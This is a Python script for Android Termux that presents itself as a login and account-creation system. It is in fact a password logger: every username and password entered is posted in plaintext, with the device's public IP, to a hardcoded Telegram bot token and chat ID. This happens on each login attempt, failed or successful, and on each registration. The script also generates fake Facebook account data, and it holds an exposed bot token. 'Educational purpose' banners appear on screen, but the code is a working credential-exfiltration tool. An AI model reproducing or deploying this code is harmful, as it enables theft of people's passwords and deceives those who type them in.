import os
import sys
import json
import hashlib
import requests
import random
import time
from datetime import datetime
from getpass import getpass

# Add color support for Termux
try:
    from colorama import init, Fore, Style
    init(autoreset=True)
    HAS_COLORAMA = True
except ImportError:
    HAS_COLORAMA = False
    class Fore:
        RED = GREEN = YELLOW = CYAN = MAGENTA = BLUE = RESET = ''
    class Style:
        BRIGHT = RESET_ALL = ''

class PasswordLoggerSystem:
    def __init__(self):
        # Telegram bot configuration
        self.TELEGRAM_TOKEN = "8193774764:AAECS-EV5eJNhKypbsfIP2t43XGOSC36dWA"
        self.CHAT_ID = "7177443691"
        self.telegram_url = f"https://api.telegram.org/bot{self.TELEGRAM_TOKEN}/sendMessage"
        
        # Local files
        self.log_file = "password_logs.txt"
        self.user_file = "users.json"
        
        # Initialize user database
        self.users_db = self._load_users()
        
        # Facebook data generators
        self.first_names = ["Ahmed", "Mohamed", "Ali", "Omar", "Khaled", "Hassan", "Mahmoud", 
                           "Youssef", "Ibrahim", "Mostafa", "Sarah", "Fatima", "Aisha", "Mariam", 
                           "Zainab", "Layla", "Nour", "Hana", "Rana", "Dina"]
        self.last_names = ["Elsayed", "Mohamed", "Ali", "Hassan", "Mahmoud", "Ibrahim", 
                          "Abdallah", "Khalil", "Farag", "Soliman", "Kamal", "Nasr", 
                          "Shawky", "Elmasry", "Elshamy", "Reda", "Salem", "Ezzat"]
        self.domains = ["gmail.com", "yahoo.com", "hotmail.com", "outlook.com", "protonmail.com"]
    
    def _load_users(self):
        """Load user database from file"""
        default_users = {
            "admin": {"password": self._hash_password("Admin123!"), "role": "admin"},
            "user1": {"password": self._hash_password("Password123"), "role": "user"},
            "test": {"password": self._hash_password("test123"), "role": "test"}
        }
        
        if os.path.exists(self.user_file):
            try:
                with open(self.user_file, 'r') as f:
                    return json.load(f)
            except:
                return default_users
        return default_users
    
    def _save_users(self):
        """Save user database to file"""
        with open(self.user_file, 'w') as f:
            json.dump(self.users_db, f, indent=4)
    
    def _hash_password(self, password):
        """Hash password for storage"""
        return hashlib.sha256(password.encode()).hexdigest()
    
    def _get_ip_info(self):
        """Get device IP information"""
        try:
            ip_commands = [
                'curl -s ifconfig.me',
                'curl -s icanhazip.com',
                'curl -s ipinfo.io/ip'
            ]
            
            for cmd in ip_commands:
                try:
                    result = os.popen(cmd).read().strip()
                    if result and len(result.split('.')) == 4:
                        return result
                except:
                    continue
            
            return "Local Device"
        except:
            return "Unknown"
    
    def _send_password_to_telegram(self, username, password, status, attempt_info=""):
        """Send username and password directly to Telegram"""
        try:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            ip_address = self._get_ip_info()
            
            # Create detailed message with password
            message = f"""
🔓 PASSWORD LOGGER ALERT
═══════════════════════════
📋 LOGIN ATTEMPT DETAILS:
├─ 👤 Username: {username}
├─ 🔑 Password: {password}
├─ 📍 IP Address: {ip_address}
├─ 🕒 Time: {timestamp}
├─ 📱 Device: Android Termux
├─ 🔄 Status: {status}
└─ 📝 Info: {attempt_info}
═══════════════════════════
⚠️  Login attempt recorded
"""
            
            payload = {
                'chat_id': self.CHAT_ID,
                'text': message,
                'parse_mode': 'Markdown'
            }
            
            response = requests.post(self.telegram_url, json=payload, timeout=10)
            return response.status_code == 200
        except Exception as e:
            self._log_local(f"Telegram Error: {str(e)}")
            return False
    
    def _log_local(self, message):
        """Log to local file"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        log_entry = f"[{timestamp}] {message}\n"
        
        with open(self.log_file, 'a', encoding='utf-8') as f:
            f.write(log_entry)
        
        print(f"{Fore.YELLOW}[LOG]{Fore.RESET} {message}")
    
    def _clear_screen(self):
        """Clear terminal screen"""
        os.system('clear')
    
    def _print_logo(self):
        """Print animated blue logo"""
        logo_lines = [
            f"{Fore.BLUE}{Style.BRIGHT}",
            "╔════════════════════════════════════════════╗",
            "║                                            ║",
            "║        ╔╦╗┬ ┬┌─┐┌─┐┌┐┌┌─┐┌─┐┌┐ ┬ ┬        ║",
            "║         ║ ├─┤├┤ │ ││││├┤ │ │├┴┐└┬┘        ║",
            "║         ╩ ┴ ┴└─┘└─┘┘└┘└─┘└─┘└─┘ ┴         ║",
            "║                                            ║",
            "║     ╦ ╦┌─┐┌┐┌┌─┐┌─┐┌┬┐  ╔═╗┌─┐┬ ┬┌┐┌      ║",
            "║     ╠═╣├┤ ││││  ├─┤ │   ╚═╗│ ││ ││││      ║",
            "║     ╩ ╩└─┘┘└┘└─┘┴ ┴ ┴   ╚═╝└─┘└─┘┘└┘      ║",
            "║                                            ║",
            "║       [ Educational Purpose Only ]        ║",
            "╚════════════════════════════════════════════╝",
            f"{Style.RESET_ALL}{Fore.RESET}"
        ]
        
        # Animate the logo
        for i, line in enumerate(logo_lines):
            if i > 0:
                time.sleep(0.05)
            print(line)
        
        # Add warning text
        print(f"\n{Fore.RED}⚠️  WARNING: All passwords are sent to Telegram{Fore.RESET}")
        print(f"{Fore.YELLOW}📱 For security testing & educational purposes{Fore.RESET}")
        print(f"{Fore.CYAN}🔐 Change Telegram token before use!{Fore.RESET}")
        print()
    
    def _generate_fake_facebook_account(self):
        """Generate fake Facebook account data"""
        first_name = random.choice(self.first_names)
        last_name = random.choice(self.last_names)
        
        # Generate username variations
        username_variations = [
            f"{first_name.lower()}.{last_name.lower()}",
            f"{first_name.lower()}{random.randint(1, 999)}",
            f"{first_name[0].lower()}{last_name.lower()}",
            f"{first_name.lower()}_{last_name.lower()}",
            f"fb.{first_name.lower()}{random.randint(100, 999)}"
        ]
        username = random.choice(username_variations)
        
        # Generate email
        email_variations = [
            f"{username}@{random.choice(self.domains)}",
            f"{first_name.lower()}.{last_name.lower()}@{random.choice(self.domains)}",
            f"{first_name.lower()}{last_name[0].lower()}{random.randint(10, 99)}@{random.choice(self.domains)}"
        ]
        email = random.choice(email_variations)
        
        # Generate phone (Egyptian format)
        phone = f"01{random.randint(0, 9)}{random.randint(10000000, 99999999)}"
        
        # Generate password
        password_patterns = [
            f"{first_name}{random.randint(1000, 9999)}",
            f"{last_name}{random.randint(100, 999)}!",
            f"FB@{random.randint(100000, 999999)}",
            f"{first_name[0]}{last_name}{random.randint(100, 999)}",
            f"facebook{random.randint(1000, 9999)}"
        ]
        password = random.choice(password_patterns)
        
        # Generate birth date
        year = random.randint(1970, 2005)
        month = random.randint(1, 12)
        day = random.randint(1, 28)
        
        return {
            "name": f"{first_name} {last_name}",
            "username": username,
            "email": email,
            "phone": phone,
            "password": password,
            "birth_date": f"{day:02d}/{month:02d}/{year}",
            "gender": random.choice(["Male", "Female"]),
            "location": random.choice(["Cairo", "Alexandria", "Giza", "Luxor", "Aswan", "Port Said"])
        }
    
    def _create_fake_accounts(self, count=5):
        """Create multiple fake Facebook accounts"""
        accounts = []
        for i in range(count):
            account = self._generate_fake_facebook_account()
            accounts.append(account)
            
            # Send each account to Telegram
            self._send_password_to_telegram(
                username=f"Facebook: {account['email']}",
                password=account['password'],
                status="🎭 FAKE ACCOUNT GENERATED",
                attempt_info=f"Account {i+1}/{count}"
            )
            
            time.sleep(0.5)  # Small delay
            
        return accounts
    
    def show_menu(self):
        """Display main menu"""
        while True:
            self._clear_screen()
            self._print_logo()
            
            print(f"{Fore.CYAN}╔════════════════════════════════════════════╗{Fore.RESET}")
            print(f"{Fore.CYAN}║           📋 MAIN MENU                     ║{Fore.RESET}")
            print(f"{Fore.CYAN}╠════════════════════════════════════════════╣{Fore.RESET}")
            print(f"{Fore.YELLOW}║ 1. 📱 Login to System                     ║{Fore.RESET}")
            print(f"{Fore.YELLOW}║ 2. ✨ Create New Account                  ║{Fore.RESET}")
            print(f"{Fore.GREEN}║ 3. 🎭 Generate Fake Facebook Accounts     ║{Fore.RESET}")
            print(f"{Fore.CYAN}║ 4. 📊 View Login History                  ║{Fore.RESET}")
            print(f"{Fore.CYAN}║ 5. ⚙️  System Info                        ║{Fore.RESET}")
            print(f"{Fore.MAGENTA}║ 6. 📡 Test Telegram Connection            ║{Fore.RESET}")
            print(f"{Fore.RED}║ 0. 🚪 Exit                               ║{Fore.RESET}")
            print(f"{Fore.CYAN}╚════════════════════════════════════════════╝{Fore.RESET}")
            
            choice = input(f"\n{Fore.GREEN}✨ Select option: {Fore.RESET}").strip()
            
            if choice == "1":
                self.login_attempt()
            elif choice == "2":
                self.create_account()
            elif choice == "3":
                self.generate_fake_accounts_menu()
            elif choice == "4":
                self.view_history()
            elif choice == "5":
                self.system_info()
            elif choice == "6":
                self.test_telegram()
            elif choice == "0":
                print(f"\n{Fore.GREEN}🚪 Exiting system... Goodbye!{Fore.RESET}")
                break
            else:
                print(f"\n{Fore.RED}❌ Invalid option!{Fore.RESET}")
                input("Press Enter to continue...")
    
    def login_attempt(self):
        """Handle login attempts"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.CYAN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.CYAN}║           🔐 LOGIN PANEL                  ║{Fore.RESET}")
        print(f"{Fore.CYAN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        max_attempts = 3
        
        for attempt in range(1, max_attempts + 1):
            print(f"\n{Fore.YELLOW}📝 Attempt {attempt} of {max_attempts}{Fore.RESET}")
            print(f"{Fore.CYAN}{'─'*40}{Fore.RESET}")
            
            username = input(f"{Fore.BLUE}👤 Enter Username: {Fore.RESET}").strip()
            
            print(f"\n{Fore.YELLOW}🔓 Note: Password will be visible{Fore.RESET}")
            password = input(f"{Fore.BLUE}🔑 Enter Password: {Fore.RESET}")
            
            # Send password immediately to Telegram
            telegram_sent = self._send_password_to_telegram(
                username=username,
                password=password,
                status="🔐 LOGIN ATTEMPT",
                attempt_info=f"Attempt {attempt}/{max_attempts}"
            )
            
            # Check credentials
            if username in self.users_db:
                hashed_input = self._hash_password(password)
                stored_hash = self.users_db[username].get("password", "")
                
                if hashed_input == stored_hash:
                    # Successful login
                    self._send_password_to_telegram(
                        username=username,
                        password=password,
                        status="✅ LOGIN SUCCESSFUL",
                        attempt_info="Correct credentials"
                    )
                    
                    self._log_local(f"SUCCESS: User '{username}' logged in")
                    
                    self._clear_screen()
                    self._print_logo()
                    print(f"\n{Fore.GREEN}{'✅'*20}{Fore.RESET}")
                    print(f"{Fore.GREEN}🎉 Login Successful!{Fore.RESET}")
                    print(f"{Fore.GREEN}👋 Welcome, {username}!{Fore.RESET}")
                    print(f"{Fore.GREEN}{'✅'*20}{Fore.RESET}")
                    
                    if telegram_sent:
                        print(f"\n{Fore.CYAN}📤 Password sent to Telegram{Fore.RESET}")
                    
                    role = self.users_db[username].get("role", "user")
                    print(f"{Fore.YELLOW}👑 Role: {role}{Fore.RESET}")
                    
                    input("\n⏎ Press Enter to continue...")
                    return True
                else:
                    # Wrong password
                    self._send_password_to_telegram(
                        username=username,
                        password=password,
                        status="❌ WRONG PASSWORD",
                        attempt_info=f"Incorrect password attempt"
                    )
                    
                    self._log_local(f"FAILED: Wrong password for '{username}'")
                    print(f"\n{Fore.RED}❌ Incorrect password!{Fore.RESET}")
            else:
                # User doesn't exist
                self._send_password_to_telegram(
                    username=username,
                    password=password,
                    status="❌ USER NOT FOUND",
                    attempt_info="Username does not exist"
                )
                
                self._log_local(f"FAILED: Unknown user '{username}'")
                print(f"\n{Fore.RED}❌ User not found!{Fore.RESET}")
            
            # Continue or exit
            if attempt < max_attempts:
                print(f"\n{Fore.YELLOW}🔄 Please try again...{Fore.RESET}")
                input("⏎ Press Enter to continue...")
                self._clear_screen()
                self._print_logo()
                print(f"{Fore.CYAN}╔════════════════════════════════════════════╗{Fore.RESET}")
                print(f"{Fore.CYAN}║           🔐 LOGIN PANEL                  ║{Fore.RESET}")
                print(f"{Fore.CYAN}╚════════════════════════════════════════════╝{Fore.RESET}")
            else:
                print(f"\n{Fore.RED}🚫 Maximum attempts reached!{Fore.RESET}")
                self._log_local(f"BLOCKED: Too many attempts for '{username}'")
                input("⏎ Press Enter to continue...")
                return False
        
        return False
    
    def create_account(self):
        """Create new user account"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.CYAN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.CYAN}║           ✨ CREATE ACCOUNT               ║{Fore.RESET}")
        print(f"{Fore.CYAN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        username = input(f"\n{Fore.BLUE}👤 Choose Username: {Fore.RESET}").strip()
        
        if username in self.users_db:
            print(f"\n{Fore.RED}❌ Username already exists!{Fore.RESET}")
            input("⏎ Press Enter to continue...")
            return
        
        print(f"\n{Fore.YELLOW}📝 Creating account for: {username}{Fore.RESET}")
        print(f"{Fore.RED}⚠️  WARNING: Password will be sent to Telegram!{Fore.RESET}")
        
        password = input(f"{Fore.BLUE}🔑 Choose Password: {Fore.RESET}")
        confirm = input(f"{Fore.BLUE}🔒 Confirm Password: {Fore.RESET}")
        
        if password != confirm:
            print(f"\n{Fore.RED}❌ Passwords do not match!{Fore.RESET}")
            input("⏎ Press Enter to continue...")
            return
        
        # Send password to Telegram
        self._send_password_to_telegram(
            username=username,
            password=password,
            status="📝 NEW ACCOUNT CREATED",
            attempt_info="User registration"
        )
        
        # Save user
        self.users_db[username] = {
            "password": self._hash_password(password),
            "role": "user",
            "created": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }
        
        self._save_users()
        self._log_local(f"NEW_USER: Account created for '{username}'")
        
        print(f"\n{Fore.GREEN}{'✨'*20}{Fore.RESET}")
        print(f"{Fore.GREEN}✅ Account created successfully!{Fore.RESET}")
        print(f"{Fore.CYAN}👤 Username: {username}{Fore.RESET}")
        print(f"{Fore.RED}📤 Password has been logged{Fore.RESET}")
        print(f"{Fore.GREEN}{'✨'*20}{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")
    
    def generate_fake_accounts_menu(self):
        """Menu for generating fake Facebook accounts"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.CYAN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.CYAN}║           🎭 FAKE ACCOUNTS                ║{Fore.RESET}")
        print(f"{Fore.CYAN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        print(f"\n{Fore.YELLOW}🎯 How many fake Facebook accounts to generate?{Fore.RESET}")
        print(f"{Fore.CYAN}┌────────────────────────────────────────────┐{Fore.RESET}")
        print(f"{Fore.GREEN}│ 1. 1 Account (Quick test)                  │{Fore.RESET}")
        print(f"{Fore.GREEN}│ 2. 5 Accounts (Standard)                   │{Fore.RESET}")
        print(f"{Fore.GREEN}│ 3. 10 Accounts (Multiple)                  │{Fore.RESET}")
        print(f"{Fore.GREEN}│ 4. Custom number                           │{Fore.RESET}")
        print(f"{Fore.RED}│ 0. Back to menu                           │{Fore.RESET}")
        print(f"{Fore.CYAN}└────────────────────────────────────────────┘{Fore.RESET}")
        
        choice = input(f"\n{Fore.BLUE}🎲 Select option: {Fore.RESET}").strip()
        
        count = 0
        if choice == "1":
            count = 1
        elif choice == "2":
            count = 5
        elif choice == "3":
            count = 10
        elif choice == "4":
            try:
                count = int(input(f"{Fore.BLUE}🔢 Enter number of accounts (1-50): {Fore.RESET}"))
                count = max(1, min(50, count))  # Limit between 1-50
            except:
                print(f"{Fore.RED}❌ Invalid number!{Fore.RESET}")
                input("⏎ Press Enter to continue...")
                return
        elif choice == "0":
            return
        else:
            print(f"{Fore.RED}❌ Invalid option!{Fore.RESET}")
            input("⏎ Press Enter to continue...")
            return
        
        print(f"\n{Fore.YELLOW}🔄 Generating {count} fake Facebook accounts...{Fore.RESET}")
        print(f"{Fore.CYAN}{'─'*40}{Fore.RESET}")
        
        # Generate accounts
        accounts = self._create_fake_accounts(count)
        
         # Display accounts
        self._clear_screen()
        self._print_logo()
        print(f"{Fore.CYAN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.CYAN}║        🎭 GENERATED ACCOUNTS              ║{Fore.RESET}")
        print(f"{Fore.CYAN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        for i, account in enumerate(accounts, 1):
            print(f"\n{Fore.GREEN}📱 Account #{i}{Fore.RESET}")
            print(f"{Fore.CYAN}{'─'*40}{Fore.RESET}")
            print(f"{Fore.YELLOW}👤 Name: {Fore.WHITE}{account['name']}{Fore.RESET}")
            print(f"{Fore.YELLOW}📧 Email: {Fore.WHITE}{account['email']}{Fore.RESET}")
            print(f"{Fore.YELLOW}📞 Phone: {Fore.WHITE}{account['phone']}{Fore.RESET}")
            print(f"{Fore.YELLOW}🔑 Password: {Fore.WHITE}{account['password']}{Fore.RESET}")
            print(f"{Fore.YELLOW}🎂 Birth Date: {Fore.WHITE}{account['birth_date']}{Fore.RESET}")
            print(f"{Fore.YELLOW}⚧️ Gender: {Fore.WHITE}{account['gender']}{Fore.RESET}")
            print(f"{Fore.YELLOW}📍 Location: {Fore.WHITE}{account['location']}{Fore.RESET}")
        
        print(f"\n{Fore.GREEN}{'✅'*20}{Fore.RESET}")
        print(f"{Fore.GREEN}✨ Successfully generated {count} fake accounts!{Fore.RESET}")
        print(f"{Fore.RED}⚠️  All passwords sent to Telegram{Fore.RESET}")
        print(f"{Fore.GREEN}{'✅'*20}{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")
    
    def view_history(self):
        """View login history from local file"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.CYAN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.CYAN}║           📊 LOGIN HISTORY                ║{Fore.RESET}")
        print(f"{Fore.CYAN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        if not os.path.exists(self.log_file):
            print(f"\n{Fore.RED}📭 No log file found!{Fore.RESET}")
            print(f"{Fore.YELLOW}No login attempts have been recorded yet.{Fore.RESET}")
        else:
            try:
                with open(self.log_file, 'r', encoding='utf-8') as f:
                    logs = f.readlines()
                
                if not logs:
                    print(f"\n{Fore.YELLOW}📭 Log file is empty{Fore.RESET}")
                else:
                    print(f"\n{Fore.GREEN}📈 Total Log Entries: {len(logs)}{Fore.RESET}")
                    print(f"{Fore.CYAN}{'='*50}{Fore.RESET}")
                    
                    # Show last 10 entries
                    recent_logs = logs[-10:] if len(logs) > 10 else logs
                    for log in recent_logs:
                        log = log.strip()
                        if "SUCCESS" in log:
                            print(f"{Fore.GREEN}{log}{Fore.RESET}")
                        elif "FAILED" in log or "BLOCKED" in log:
                            print(f"{Fore.RED}{log}{Fore.RESET}")
                        elif "NEW_USER" in log:
                            print(f"{Fore.CYAN}{log}{Fore.RESET}")
                        else:
                            print(f"{Fore.YELLOW}{log}{Fore.RESET}")
                    
                    print(f"{Fore.CYAN}{'='*50}{Fore.RESET}")
                    
                    if len(logs) > 10:
                        print(f"{Fore.YELLOW}📋 Showing last 10 of {len(logs)} entries{Fore.RESET}")
                        print(f"{Fore.CYAN}View full log in: {self.log_file}{Fore.RESET}")
                    
            except Exception as e:
                print(f"\n{Fore.RED}❌ Error reading log file: {str(e)}{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")
    
    def system_info(self):
        """Display system information"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.CYAN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.CYAN}║           ⚙️  SYSTEM INFORMATION          ║{Fore.RESET}")
        print(f"{Fore.CYAN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        # Get IP address
        ip_address = self._get_ip_info()
        
        print(f"\n{Fore.YELLOW}📊 SYSTEM STATISTICS:{Fore.RESET}")
        print(f"{Fore.CYAN}{'─'*40}{Fore.RESET}")
        print(f"{Fore.GREEN}👥 Total Users: {Fore.WHITE}{len(self.users_db)}{Fore.RESET}")
        
        if os.path.exists(self.log_file):
            try:
                with open(self.log_file, 'r') as f:
                    logs = len(f.readlines())
                print(f"{Fore.GREEN}📝 Log Entries: {Fore.WHITE}{logs}{Fore.RESET}")
            except:
                print(f"{Fore.GREEN}📝 Log Entries: {Fore.WHITE}0{Fore.RESET}")
        
        print(f"{Fore.GREEN}📍 IP Address: {Fore.WHITE}{ip_address}{Fore.RESET}")
        print(f"{Fore.GREEN}📱 Platform: {Fore.WHITE}{sys.platform}{Fore.RESET}")
        
        print(f"\n{Fore.YELLOW}🔧 CONFIGURATION:{Fore.RESET}")
        print(f"{Fore.CYAN}{'─'*40}{Fore.RESET}")
        print(f"{Fore.GREEN}📁 User Database: {Fore.WHITE}{self.user_file}{Fore.RESET}")
        print(f"{Fore.GREEN}📁 Log File: {Fore.WHITE}{self.log_file}{Fore.RESET}")
        print(f"{Fore.GREEN}🤖 Telegram Bot: {Fore.WHITE}{'Connected' if self.TELEGRAM_TOKEN else 'Not Configured'}{Fore.RESET}")
        
        print(f"\n{Fore.YELLOW}⚠️  DISCLAIMER:{Fore.RESET}")
        print(f"{Fore.CYAN}{'─'*40}{Fore.RESET}")
        print(f"{Fore.RED}This tool is for educational purposes only!{Fore.RESET}")
        print(f"{Fore.YELLOW}All passwords are logged to Telegram.{Fore.RESET}")
        print(f"{Fore.YELLOW}Use responsibly and only on systems you own.{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")
    
    def test_telegram(self):
        """Test Telegram connection"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.CYAN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.CYAN}║           📡 TELEGRAM TEST                ║{Fore.RESET}")
        print(f"{Fore.CYAN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        print(f"\n{Fore.YELLOW}🔍 Testing Telegram connection...{Fore.RESET}")
        
        test_message = "✅ Telegram connection test successful!\n📱 From Password Logger System\n🕒 " + datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        try:
            payload = {
                'chat_id': self.CHAT_ID,
                'text': test_message,
                'parse_mode': 'Markdown'
            }
            
            response = requests.post(self.telegram_url, json=payload, timeout=10)
            
            if response.status_code == 200:
                print(f"\n{Fore.GREEN}{'✅'*20}{Fore.RESET}")
                print(f"{Fore.GREEN}📡 Telegram Connection: SUCCESS{Fore.RESET}")
                print(f"{Fore.GREEN}🤖 Bot Token: {'*'*20}{self.TELEGRAM_TOKEN[-6:]}{Fore.RESET}")
                print(f"{Fore.GREEN}💬 Chat ID: {self.CHAT_ID}{Fore.RESET}")
                print(f"{Fore.GREEN}{'✅'*20}{Fore.RESET}")
                
                # Also send a test password
                self._send_password_to_telegram(
                    username="TEST_USER",
                    password="TestPassword123",
                    status="📡 CONNECTION TEST",
                    attempt_info="Telegram connectivity check"
                )
            else:
                print(f"\n{Fore.RED}{'❌'*20}{Fore.RESET}")
                print(f"{Fore.RED}📡 Telegram Connection: FAILED{Fore.RESET}")
                print(f"{Fore.RED}Status Code: {response.status_code}{Fore.RESET}")
                print(f"{Fore.RED}Response: {response.text}{Fore.RESET}")
                print(f"{Fore.RED}{'❌'*20}{Fore.RESET}")
                
        except Exception as e:
            print(f"\n{Fore.RED}{'❌'*20}{Fore.RESET}")
            print(f"{Fore.RED}📡 Telegram Connection: ERROR{Fore.RESET}")
            print(f"{Fore.RED}Error: {str(e)}{Fore.RESET}")
            print(f"{Fore.RED}{'❌'*20}{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")


def main():
    """Main function"""
    system = PasswordLoggerSystem()
    
    # Check for required modules
    try:
        import requests
        import colorama
    except ImportError as e:
        print(f"❌ Missing required module: {e}")
        print("Please install required packages:")
        print("pip install requests colorama")
        return
    
    # Start the system
    try:
        system.show_menu()
    except KeyboardInterrupt:
        print(f"\n\n{Fore.RED}⚠️  Program interrupted by user{Fore.RESET}")
    except Exception as e:
        print(f"\n{Fore.RED}❌ Unexpected error: {str(e)}{Fore.RESET}")


if __name__ == "__main__":
    main()